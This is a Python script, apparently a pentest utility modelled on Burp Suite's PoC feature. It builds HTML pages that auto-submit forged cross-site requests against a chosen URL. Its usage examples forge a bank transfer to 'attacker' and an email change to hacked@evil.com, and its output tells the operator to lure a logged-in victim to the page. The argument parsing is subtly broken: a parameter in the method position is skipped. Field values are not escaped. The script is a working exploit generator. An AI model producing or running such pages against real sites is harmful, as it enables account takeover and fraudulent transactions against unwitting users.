import sys
from urllib.parse import urlparse, parse_qs

# generates a CSRF proof-of-concept HTML page
# useful when writing pentest reports — gives devs something to actually run
# inspired by Burp Suite's "Generate CSRF PoC" feature

def generate_poc(url, method="POST", params=None, title="CSRF PoC"):
    """
    Generate a standalone HTML page that auto-submits a forged request.
    Useful for demonstrating CSRF vulnerabilities in reports.
    """
    method = method.upper()

    if params is None:
        # try to extract from URL if GET
        parsed = urlparse(url)
        qs = parse_qs(parsed.query)
        params = {k: v[0] for k, v in qs.items()}
        # strip query from url for form action
        url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"

    fields_html = ""
    for name, value in params.items():
        fields_html += f'    <input type="hidden" name="{name}" value="{value}">\n'

    html = f"""<!DOCTYPE html>
<html>
<head>
  <title>{title}</title>
</head>
<body>
  <h2>CSRF Proof of Concept</h2>
  <p>This page demonstrates a CSRF vulnerability. The form below will auto-submit
  when opened in a victim's browser while they are logged into the target site.</p>

  <form id="csrf-form" action="{url}" method="{method}">
{fields_html}    <input type="submit" value="Submit (manual trigger)">
  </form>

  <script>
    // auto-submits on page load — victim just needs to visit this page
    document.getElementById("csrf-form").submit();
  </script>

  <hr>
  <small>
    Generated for security testing purposes only.<br>
    Target: {url}<br>
    Method: {method}
  </small>
</body>
</html>"""
    return html


def main():
    if len(sys.argv) < 2:
        print("Usage: python csrf_poc.py <url> [method] [param=value ...]")
        print()
        print("Examples:")
        print("  python csrf_poc.py https://bank.com/transfer?to=attacker&amount=1000")
        print("  python csrf_poc.py https://site.com/change-email POST email=hacked@evil.com")
        sys.exit(0)

    url = sys.argv[1]
    method = sys.argv[2] if len(sys.argv) > 2 and sys.argv[2].upper() in ("GET", "POST") else "POST"

    # parse extra params from args
    extra_params = {}
    start = 3 if method in ("GET", "POST") else 2
    for arg in sys.argv[start:]:
        if "=" in arg:
            k, v = arg.split("=", 1)
            extra_params[k] = v

    poc = generate_poc(url, method, extra_params if extra_params else None)

    outfile = "csrf_poc.html"
    with open(outfile, "w") as f:
        f.write(poc)

    print(f"[+] PoC saved to: {outfile}")
    print(f"    Open it in a browser while victim is logged into {urlparse(url).netloc}")
    print(f"\n--- Preview ---")
    print(poc[:500] + "...")


if __name__ == "__main__":
    main()
